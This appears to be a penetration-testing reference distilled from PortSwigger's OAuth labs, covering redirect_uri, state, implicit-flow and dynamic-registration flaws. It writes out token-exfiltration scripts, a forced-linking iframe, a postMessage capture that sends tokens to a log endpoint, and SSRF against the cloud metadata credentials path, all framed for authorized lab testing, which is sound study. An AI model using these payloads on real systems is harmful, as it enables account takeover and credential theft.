# OAuth Authentication Vulnerabilities

Reference-only distillation of PortSwigger Web Security Academy material.
This never grants authorization for any target. All techniques below assume
testing against your own accounts on a target you are authorized to test.

## Sources

Official PortSwigger Web Security Academy pages, read 2026-11-14:

- OAuth grant types page (read in full via page fetch):
  `https://portswigger.net/web-security/oauth/grant-types`
- OAuth topic page (lines 0–200 of 363 read via page fetch; the remainder
  failed with an upstream 429 — see Coverage):
  `https://portswigger.net/web-security/oauth`
- Preventing OAuth vulnerabilities (official-page excerpts):
  `https://portswigger.net/web-security/oauth/preventing`
- Individual lab pages (official-page excerpts; full URLs in Coverage).

## When and where to test

OAuth is authorization delegation that applications routinely misuse as
authentication: the client app calls the provider's userinfo endpoint
(e.g. `/me`, `/userinfo`) with the access token and treats the returned
profile data as the user's identity. The three parties are the user, the
client application, and the OAuth service (provider). Test:

- **The authorization request** (`GET /auth?client_id=...&redirect_uri=...
  &response_type=...&scope=...&state=...`): `redirect_uri` validation,
  `state` presence/binding, `response_type` handling, scope validation.
- **The callback / redirect endpoint** (`/oauth-callback`,
  `/oauth-linking`): what happens to the code/token on arrival, whether
  codes are bound to a session, whether `state` is checked.
- **The token exchange** (authorization-code flow): server-to-server
  exchange of code + `client_secret`; whether `redirect_uri` is
  re-validated at the token endpoint.
- **The implicit flow** (`response_type=token`): tokens delivered in the
  URL fragment, extracted by client-side JavaScript — no back-channel,
  so anything the browser posts to the client app about the user is
  attacker-influenceable.
- **Account linking flows** ("attach a social profile", "log in with
  social media"): linking is a second, often less-protected OAuth flow.
- **Provider configuration and discovery**: `/.well-known/oauth-authorization-server`
  and `/.well-known/openid-configuration` reveal endpoints, including
  dynamic client registration (`/reg`).
- **OpenID Connect additions**: `id_token` validation, `nonce` handling,
  dynamic client registration metadata (`logo_uri`, `redirect_uris`).

Flows (from the grant-types page):

- **Authorization-code flow (7 steps):** authorization request
  (`client_id`, `redirect_uri`, `response_type=code`, `scope`, `state`)
  → user login/consent at the provider → code granted to the callback
  → client exchanges code + `client_secret` server-to-server for a token
  → token granted → client calls `/userinfo` with the Bearer token →
  resource/profile granted.
- **Implicit flow (5 steps):** authorization request with
  `response_type=token` → login/consent → token granted in the URL
  fragment → client-side JavaScript extracts it → userinfo call.
  No back-channel exchange exists to bind anything server-side.

## Detection probes

Ordered minimal to deep. Use your own OAuth accounts on both the client
and provider sides throughout.

1. **Flow mapping.** Proxy a full login; record every request: the
   authorization request, consent, callback, token exchange, and
   userinfo call. Note `response_type`, `redirect_uri`, `state`,
   `nonce`, `scope`, and where the code/token appears (query vs
   fragment).
2. **`redirect_uri` validation probe.** Replay the authorization request
   with `redirect_uri` set to (a) your own server, (b) the registered
   URI with appended characters, (c) the registered URI with `/../`
   traversal, (d) a subdomain/suffix variant. Any acceptance beyond an
   exact match is a finding.
3. **`state` probe.** Remove `state` from the authorization request and
   from the callback; replay a callback URL in a fresh browser context.
   If the flow completes without `state`, or with an unbound/guessable
   `state`, CSRF and code-injection attacks are possible.
4. **Implicit-flow trust probe.** In an implicit flow, find the request
   where the browser reports the user's identity to the client app
   (often a POST with the token and profile data). Tamper the identity
   fields (email/username) and see whether the client app trusts them.
5. **Code replay probe.** Capture your own authorization code; replay it
   at the callback from a different session/browser. If it logs you in
   without binding to the originating session, stolen codes are usable.
6. **Userinfo probe.** Call the userinfo endpoint (`/me`) directly with
   your token; then with a tampered/expired token, and with no token.
   Note what data it returns and whether the client app would accept
   that data as identity.
7. **Linking-flow probe.** Walk the "attach social profile" flow; check
   whether its authorization request carries `state`, and whether its
   callback (`/oauth-linking`) can be driven cross-site (e.g. via an
   iframe) while a victim session is active.
8. **Discovery probe.** Fetch `/.well-known/openid-configuration`; note
   the registration endpoint (`/reg`) and try unauthenticated dynamic
   registration. If registration is open, audit every metadata field
   the provider later fetches or renders (`logo_uri`, `client_uri`,
   `jwks_uri`, `redirect_uris`).
9. **Fragment-leak probe.** For implicit flows, check whether the token
   fragment survives redirects through the client app (open redirects,
   `postMessage` handlers, error pages, analytics) to another origin.
10. **Scope probe.** Request broader scopes than the app normally asks
    for; check whether the provider grants them and whether the client
    app validates the granted scope against what it requested.

## Test cases

### 1. Authentication bypass via OAuth implicit flow — Apprentice

- **Technique taught:** in a flawed implicit implementation, the client
  app implicitly trusts user data the browser posts to it along with
  the token — so the identity can simply be edited.
- **Steps:** complete the OAuth login while proxying; find the request
  where the browser posts the retrieved profile data (and token) to the
  client app's own endpoint (e.g. `POST /authenticate`). Tamper the
  email/username field to another user's address and resend: the client
  app logs you in as that user because it never verified the data
  against the provider itself.
- **Key payload:** edited identity field (email/username) in the
  client-side profile-submission request.

### 2. SSRF via OpenID dynamic client registration — Practitioner

- **Technique taught:** unauthenticated dynamic client registration plus
  a provider that fetches client-supplied URLs lets you make the
  provider issue server-side requests to internal targets.
- **Steps:** fetch `/.well-known/openid-configuration` and find the
  registration endpoint (`/reg`). Register your own client with
  `POST /reg`, supplying a `redirect_uris` array — no authentication
  required; the response gives you a `client_id`. Observe that the
  authorization/consent page displays the client logo fetched from
  `/client/<CLIENT-ID>/logo`, and that OpenID lets clients declare the
  logo URL via `logo_uri` at registration. Re-register with `logo_uri`
  pointing at a collaborator/interaction URL to confirm the provider
  fetches it, then point `logo_uri` at the cloud metadata endpoint
  (`http://169.254.169.254/latest/meta-data/iam/security-credentials/...`).
  Fetching `/client/<new-ID>/logo` returns the provider's cloud
  credentials in the response.
- **Key payloads:** `POST /reg` JSON with `redirect_uris` and
  `logo_uri`; `GET /client/<CLIENT-ID>/logo` to trigger the fetch.

### 3. Forced OAuth profile linking — Practitioner

- **Technique taught:** a missing `state` parameter on the account-linking
  flow lets an attacker force a victim's account to link to the
  attacker's social profile — then the attacker logs in as the victim
  via that profile.
- **Steps:** link your own social profile to your own blog account and
  study the flow: the authorization request sends the code to
  `/oauth-linking` and carries no `state`. Start a fresh linking flow
  with interception on; capture the `GET /oauth-linking?code=...`
  request and drop it so the code stays unused. Host an iframe pointing
  at that captured URL; when the victim's browser loads it (while logged
  in to the blog), the flow completes using *your* social profile and
  attaches it to the *victim's* account. Log in via the social profile
  and you are the victim.
- **Key payload:** `<iframe src="https://<target>/oauth-linking?code=<unused-code>"></iframe>`.

### 4. OAuth account hijacking via redirect_uri — Practitioner

- **Technique taught:** an unvalidated `redirect_uri` leaks
  authorization codes to any domain; combined with an active provider
  session, a victim's code can be harvested cross-site.
- **Steps:** study the authorization request in proxy history. Confirm
  `redirect_uri` accepts arbitrary values and that the response
  redirects to your value carrying the code. Host an iframe whose `src`
  is the authorization URL with `redirect_uri` pointing at your server
  and `response_type=code`; when the victim loads it, their active
  provider session silently grants a code to your server. Copy the code
  from your access log, then visit the client's callback yourself:
  `/oauth-callback?code=<stolen-code>` — the flow completes and you are
  logged in as the victim.
- **Key payload:** authorization URL with
  `redirect_uri=https://<your-server>` and `response_type=code`, framed
  in an iframe; stolen code replayed at `/oauth-callback?code=...`.

### 5. Stealing OAuth access tokens via an open redirect — Practitioner

- **Technique taught:** `redirect_uri` whitelist bypass via path
  traversal, chained into an open redirect, leaks implicit-flow tokens
  (URL fragments survive same-origin redirects and reach your server).
- **Steps:** confirm `redirect_uri` rejects external domains but accepts
  appended characters including `/../` traversal. Prove traversal by
  redirecting the token to a blog post URL
  (`/oauth-callback/../post?postId=1`) — the token arrives in the URL
  fragment. Find the open redirect (`GET /post/next?path=...` accepts
  absolute URLs). Combine: an authorization URL whose `redirect_uri`
  traverses to the open redirect, which forwards the victim to your
  exploit page. Host a script that moves the fragment into a query
  string (`window.location = '/?' + document.location.hash.substr(1)`)
  so the token lands in your access log. Replay the stolen token
  against `GET /me` with `Authorization: Bearer <token>` to fetch the
  victim's data.
- **Key payloads:** `redirect_uri=https://<target>/oauth-callback/../post/next?path=https://<your-server>/exploit`;
  `response_type=token`; fragment-exfiltration script.

### 6. Stealing OAuth access tokens via a proxy page — Expert

- **Technique taught:** the same `redirect_uri` traversal, but the token
  is delivered to a same-origin page that `postMessage`s its own URL to
  any origin — a built-in exfiltration proxy.
- **Steps:** confirm `redirect_uri` traversal as in case 5. Audit the
  site's pages: the comment form (`/post/comment/comment-form`) is
  iframed on blog posts and uses `postMessage()` to send
  `window.location.href` to its parent with target origin `*`. Craft an
  authorization URL whose `redirect_uri` traverses to the comment form,
  framed in an iframe on your exploit page, with a `message` listener
  that logs what it receives. When the victim loads it, the token
  fragment rides to the comment form, which posts the full URL —
  fragment included — to your listener. Replay the token at `GET /me`.
- **Key payloads:** `redirect_uri=https://<target>/oauth-callback/../post/comment/comment-form`;
  `response_type=token`; parent-page `message` event listener capturing
  `event.data`.

## Bypass library

### redirect_uri validation flaws

- **No validation:** arbitrary `redirect_uri` accepted; codes/tokens go
  anywhere.
- **Flawed pattern matching:** whitelists implemented with regexes or
  prefix/suffix checks that accept appended characters, subdomains, or
  sibling domains (`victim.com.evil-user.net`,
  `evil-victim.com`).
- **Path traversal:** `/../` sequences appended to a whitelisted URI
  redirect the token to other pages on the same origin — the pivot for
  open-redirect and proxy-page chains.
- **Missing re-validation:** `redirect_uri` checked at authorization
  but not re-sent/checked at the token endpoint.
- **Fragment preservation:** implicit-flow tokens live in the fragment,
  which browsers preserve across redirects — any redirect chain ending
  off-origin (or at a leaky page) exfiltrates the token.

### state / nonce flaws

- **Missing `state`:** linking and login callbacks become CSRF-able;
  codes can be injected into a victim's session (forced linking, login
  CSRF).
- **Unbound `state`:** a `state` value not tied to the user's session
  (e.g. no session hash) can be replayed across sessions.
- **Missing/unchecked `nonce` (OpenID):** replayed `id_token`s are
  accepted; check `nonce` binding on the client side.

### Implicit-flow trust flaws

- **Client-side identity trust:** the client app accepts profile data
  posted by the browser instead of calling userinfo itself — edit the
  identity fields.
- **Token in fragment + leaky pages:** any page that reflects the URL,
  posts it cross-origin, or redirects it onward leaks the token.

### Dynamic registration flaws

- **Unauthenticated `/reg`:** anyone can register a client; audit every
  metadata field the provider later fetches (`logo_uri` → SSRF,
  `jwks_uri` → key confusion, `client_uri`/`tos_uri` → fetch/redirect).
- **Unverified registration data:** the provider fetches or renders
  attacker URLs without validation or allowlisting.

### Scope validation flaws

- **Over-scoping:** requesting scopes beyond what the app needs may be
  granted and never checked by the client; tokens may also be accepted
  by resource servers for a different `client_id` than the one they
  were issued to.

## Payloads

- Authorization request shape:
  `/auth?client_id=<id>&redirect_uri=<uri>&response_type=code|token&scope=openid%20profile%20email&state=<state>&nonce=<nonce>`
- `redirect_uri` probes: your domain; registered URI + `/../post?postId=1`;
  registered URI + appended path; sibling-domain variants.
- Callback replay: `/oauth-callback?code=<code>`,
  `/oauth-linking?code=<code>`.
- Forced-linking iframe:
  `<iframe src="https://<target>/oauth-linking?code=<code>"></iframe>`.
- Fragment exfiltration: `window.location = '/?' + document.location.hash.substr(1)`.
- `postMessage` capture: `window.addEventListener('message', e => { fetch('/log?' + encodeURIComponent(e.data)) })`.
- Registration: `POST /reg` with
  `{"redirect_uris":["https://<your-app>/cb"], "logo_uri":"<target-or-collaborator-URL>", ...}`.
- Userinfo replay: `GET /me` with `Authorization: Bearer <token>`.
- Discovery: `/.well-known/openid-configuration`,
  `/.well-known/oauth-authorization-server`.

## Impact notes

A confirmed finding in this lane typically proves one of:

- **Account takeover** — stolen authorization codes or access tokens,
  forced profile linking, and implicit-flow identity tampering all end
  in logging in as another user (including administrators).
- **Token theft at scale** — a `redirect_uri` flaw plus a redirect or
  proxy chain turns one crafted link into harvested tokens for any
  user who loads it.
- **SSRF / cloud credential exposure** — dynamic registration metadata
  that the provider fetches can reach internal endpoints and the cloud
  metadata service.

## Safe-testing notes

- Use only your own accounts on both the client application and the
  OAuth provider. Never harvest, replay, or use a real user's code or
  token.
- Cross-site exploit proofs (iframes, redirect chains) must be tested
  against your own victim session in your own browser — never deliver
  an exploit to a real user.
- SSRF probes via `logo_uri` and similar fields must target only
  endpoints you control (collaborator/interaction servers) plus, where
  the program allows, the documented metadata endpoint read-only proof
  on the test environment — never production internal systems, and
  never exfiltrate real credentials.
- Do not register clients or modify provider configuration on shared
  production providers outside the program's scope.
- Stop at PII: if a token or code returns another user's data, stop and
  record only the proof of acceptance.

## Coverage

- **Labs enumerated: 6** (all labs named in the task brief for this
  category, each verified against official pages).
- **Levels:** taken from the task brief / Academy structure (implicit
  flow: Apprentice; SSRF, forced linking, redirect_uri hijacking, open
  redirect: Practitioner; proxy page: Expert). Levels were not captured
  in the retrieved official excerpts and should be re-confirmed on the
  lab pages if level precision matters.
- **Pages fetched in full:** OAuth grant types page; OAuth topic page
  lines 0–200 of 363.
- **Pages grounded via official-page search excerpts:** OAuth prevention
  page and all 6 lab pages.
- **Gaps (load failures, content not invented):**
  - `browser.open` of the OAuth topic page remainder (line 200 onward,
    covering redirect_uri exploitation detail and the OpenID Connect
    section) failed with an upstream 429 rate-limit error; that exact
    request was not repeated. Equivalent grounding was obtained from
    the six lab pages and the prevention page, which cover the same
    redirect_uri / state / OpenID material in exploit form.
  - The official "View all OAuth labs" list page was not fetched; lab
    inventory was verified via the topic page and individual lab pages.
- **Lab page URLs (verbatim, from search results):**
  - `https://portswigger.net/web-security/oauth/lab-oauth-authentication-bypass-via-oauth-implicit-flow`
  - `https://portswigger.net/web-security/oauth/openid/lab-oauth-ssrf-via-openid-dynamic-client-registration`
  - `https://PORTSWIGGER.NET/web-security/oauth/lab-oauth-forced-oauth-profile-linking`
  - `https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri`
  - `https://PORTSWIGGER.NET/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect`
  - `https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page`
